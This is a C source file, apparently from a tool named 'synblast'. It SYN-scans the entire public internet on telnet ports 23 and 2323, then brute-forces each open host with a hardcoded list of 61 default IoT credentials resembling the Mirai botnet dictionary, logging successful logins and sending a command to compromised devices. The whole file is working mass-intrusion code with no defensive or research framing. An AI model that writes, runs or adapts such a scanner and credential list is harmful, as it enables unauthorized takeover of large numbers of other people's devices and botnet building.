#include <math.h>
#include "synblast/logging/logging.h"
#include "synblast/picker/addr/cidr.h"
#include "synblast/picker/picker.h"
#include "synblast/pump/list.h"
#include "telnet.h"
#include "synblast/pump/ctx.h"
#include "synblast/logging/logging.h"
#include <stdint.h>
#include <stdio.h>
#include <uv.h>

struct auth_t {
    char *user;
    char *pswd;
};



int stl_getlast_safe(scan_target_list_t *list, uv_mutex_t *lock, scan_target_t *out) {
    uv_mutex_lock(lock);
    if (!list || !out) {
        uv_mutex_unlock(lock);
        return 1;
    }
    stl_pop(list, out);
    uv_mutex_unlock(lock);
    return 0;
}

int stl_is_empty_safe(scan_target_list_t *list, uv_mutex_t *lock)
{
    uv_mutex_lock(lock);
    if(!list)
    {
        uv_mutex_unlock(lock);
        return -1;
    }
    int yes = list->len == 0;
    uv_mutex_unlock(lock);
    return yes;
}



void on_login(const char *addr, int port, const char *username, const char *password) {
    info_m(1, "%s[+] Login success -> %s:%d | %s:%s%s\n", ANSI_GREEN, addr, port, username, password, ANSI_RESET);
}


int ipv4_repr_u8_4(const uint8_t ip[4], char *buf, uint32_t cap) {
    if (!ip || !buf || cap == 0) return -1;
    return snprintf(buf, cap, "%u.%u.%u.%u", ip[0], ip[1], ip[2], ip[3]);
}


uint32_t get_mem(const telnet_state_t *t) {
    if (!t) return 0;

    size_t total = sizeof(*t);

    for (int i = 0; i < STATE_COUNT; i++) {
        if (t->phase_re[i]) {
            size_t sz = 0;
            pcre2_pattern_info(t->phase_re[i], PCRE2_INFO_SIZE, &sz);
            total += sz;
        }
    }

    if (t->fail_re) {
        size_t sz = 0;
        pcre2_pattern_info(t->fail_re, PCRE2_INFO_SIZE, &sz);
        total += sz;
    }

    return (uint32_t)total;
}

int auth_pair_count = 61;
static struct auth_t auth_pairs[61] = {
{ "root",          "xc3511"       }, { "root",          "vizxv"        }, { "root",          "admin"        }, { "admin",         "admin"        },
{ "root",          "888888"       }, { "root",          "xmhdipc"      }, { "root",          "default"      }, { "root",          "juantech"     },
{ "root",          "123456"       }, { "root",          "54321"        }, { "support",       "support"      }, { "root",          ""             },
{ "admin",         "password"     }, { "root",          "root"         }, { "root",          "12345"        }, { "user",          "user"         },
{ "admin",         ""             }, { "root",          "pass"         }, { "admin",         "admin1234"    }, { "root",          "1111"         },
{ "admin",         "smcadmin"     }, { "admin",         "1111"         }, { "root",          "666666"       }, { "root",          "password"     },
{ "root",          "1234"         }, { "root",          "klv123"       }, { "Administrator", "meinsm"       }, { "service",       "service"      },
{ "supervisor",    "supervisor"   }, { "guest",         "guest"        }, { "guest",         "12345"        }, { "admin1",        "password"     },
{ "administrator", "1234"         }, { "666666",        "666666"       }, { "888888",        "888888"       }, { "ubnt",          "ubnt"         },
{ "root",          "klv1234"      }, { "root",          "Zte521"       }, { "root",          "hi3518"       }, { "root",          "jvbzd"        },
{ "root",          "anko"         }, { "root",          "zlxx."        }, { "root",          "7ujMko0vizxv" }, { "root",          "7ujMko0admin" },
{ "root",          "system"       }, { "root",          "ikwb"         }, { "root",          "dreambox"     }, { "root",          "user"         },
{ "root",          "realtek"      }, { "root",          "00000000"     }, { "admin",         "1111111"      }, { "admin",         "1234"         },
{ "admin",         "12345"        }, { "admin",         "54321"        }, { "admin",         "123456"       }, { "admin",         "7ujMko0admin" },
{ "admin",         "4321"         }, { "admin",         "pass"         }, { "admin",         "meinsm"       }, { "tech",          "tech"         },
{ "mother",        "fucker"       }
};


int telnet_start_tasks(syn_scan_ctx_t *ctx, uv_loop_t *loop, uv_mutex_t *mutex, uint64_t timeout_ms, char *cmd, size_t max_memfootprint_MB)
{
    max_memfootprint_MB = max_memfootprint_MB * 1024 * 1024;
    size_t mem_footprint = 0;
    scan_target_t target;

    while (mem_footprint < max_memfootprint_MB && stl_getlast_safe(&ctx->open, mutex, &target) == 0)
    {
        if(stl_is_empty_safe(&ctx->open, mutex))
        {
            Sleep(100);
            continue;
        }
        char addr[32];
        ipv4_repr_u8_4(target.ip, addr, sizeof(addr));
        info_m(1, "about to start telnet session for %s:%u", addr, target.port);

        for (int i = 0; i < auth_pair_count; i++)
        {
            if (mem_footprint >= max_memfootprint_MB) break;

            struct auth_t pair = auth_pairs[i];
            telnet_state_t *ts = telnet_task_new();
            if (ts)
            {
                telnet_try_login(loop, ts, NULL, addr, (int)target.port, timeout_ms, pair.user, pair.pswd, cmd, on_login);
                uint32_t ramfp = get_mem(ts);
                info_m(1, "memory foot print reached %lu", mem_footprint);
                mem_footprint += ramfp;
            }
        }
    }
    syn_scan_trigger_quit(ctx, SYN_SCAN_QUIT_CTRL_C, "NOT CTRL+C JUST RAN OUTTA MEM :>");
    info_m(1, "exiting...");
    return 0;
}






int main() {
    logger_init(LOG_MANDATORY_INFO);
    info_m(1, "starting the syn scanner...");
    uv_mutex_t lock;

    // 1. Initialize the mutex (returns 0 on success)
    if (uv_mutex_init(&lock) != 0) {
        info_m(1, "Failed to init mutex\n");
        return 1;
    }
    uv_loop_t *loop = uv_default_loop();
    syn_scan_ctx_t ctx;
    char *key = "const uint8_t *key";
    syn_scan_init_ctx_flat(&ctx, "0.0.0.0/0", "23, 2323", 1000, PICKER_EXCLUDE_PRIVATE_RANGES, 63232, (uint8_t*)key, strlen(key) - 1, 100000, 20, 1, 100, 1024, NULL, NULL);
    char ctx_info[2048];
    if (syn_ctx_sprintf(&ctx, ctx_info, sizeof(ctx_info)) >= 0)
        info_m(1, "Scan configuration:\n%s", ctx_info);
    for(;;)
    {
        info_m(1, "press n to start the telnet tasks");
        if(getchar() == 'n')
        {
            telnet_start_tasks(&ctx, loop, &lock, 5000, "hello from libuv!", 2);
            info_m(1, "breaking...");
            break;
        }
        Sleep(100);
    }
    info_m(1, "about to run the uv loop");
    uv_run(loop, UV_RUN_DEFAULT);
}
